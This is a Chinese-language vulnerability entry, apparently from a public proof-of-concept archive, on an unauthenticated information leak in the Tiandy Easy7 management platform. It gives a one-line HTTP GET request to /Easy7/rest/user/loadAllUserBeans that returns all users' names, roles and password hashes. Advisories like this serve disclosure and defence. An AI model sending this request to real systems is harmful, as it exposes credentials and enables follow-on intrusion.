---
title: 天地伟业 Easy7 /Easy7/rest/user/loadAllUserBeans 信息泄露漏洞
cve: ''
severity: 高危
type: 信息泄露
vendor: 天地伟业
product: 天地伟业Easy7
published: '2026-03-09'
poc: Public
language: http
source: https://gobysec.net/updates#
biupoc_url: https://poc.biu.life/ti/l31Vu0QXfav9G0ZkfrFWeSspvnKeXypVw20AaccXh-l04e6I6-iTpTlpl83vFBFS2683Wa5ZV1WVPmWOXleYb-IDKwSoyjDR3GKefzivVCWGq1VYO6er6Edm6-Sz
references:
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-39060
- https://security.zone.ci/secarticles/wx/509133.html
- https://www.gm7.org/archives/51705
- https://zone.ci/secarticles/wx/511883.html
- https://www.gm7.org/archives/51472
- https://security.zone.ci/e/tags/?tagname=rest
---

# 天地伟业 Easy7 /Easy7/rest/user/loadAllUserBeans 信息泄露漏洞

> 数据来源：[BiuPoC](https://poc.biu.life/ti/l31Vu0QXfav9G0ZkfrFWeSspvnKeXypVw20AaccXh-l04e6I6-iTpTlpl83vFBFS2683Wa5ZV1WVPmWOXleYb-IDKwSoyjDR3GKefzivVCWGq1VYO6er6Edm6-Sz) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **漏洞类型**：信息泄露
- **影响产品**：天地伟业Easy7
- **收录日期**：2026-03-09
- **PoC 状态**：Public

## 描述

天地伟业 Easy7 是一款面向安防场景的综合管理平台，提供设备接入、用户权限管理、视频监控等核心功能。其/Easy7/rest/user/loadAllUserBeans接口存在未授权的敏感信息泄露漏洞，该漏洞源于接口未对访问请求进行有效的身份认证和权限校验，且未对返回结果做数据脱敏处理。未授权攻击者可直接访问该接口，无需任何认证凭证即可获取系统内所有用户的敏感信息，包括用户名、角色权限、加密后的密码哈希、用户状态等核心数据，严重破坏平台的身份认证体系，为后续暴力破解、越权访问等攻击行为提供关键信息支撑。

## PoC

```http
GET /Easy7/rest/user/loadAllUserBeans HTTP/1.1
```

独立文件：[`pocs/2026/2026_天地伟业-easy7-easy7-rest-user-loadalluserbeans-信息泄露漏洞.http`](../../pocs/2026/2026_天地伟业-easy7-easy7-rest-user-loadalluserbeans-信息泄露漏洞.http)


## 参考链接

- 来源：https://gobysec.net/updates#
- https://www.cnvd.org.cn/flaw/show/CNVD-2021-39060
- https://security.zone.ci/secarticles/wx/509133.html
- https://www.gm7.org/archives/51705
- https://zone.ci/secarticles/wx/511883.html
- https://www.gm7.org/archives/51472
- https://security.zone.ci/e/tags/?tagname=rest
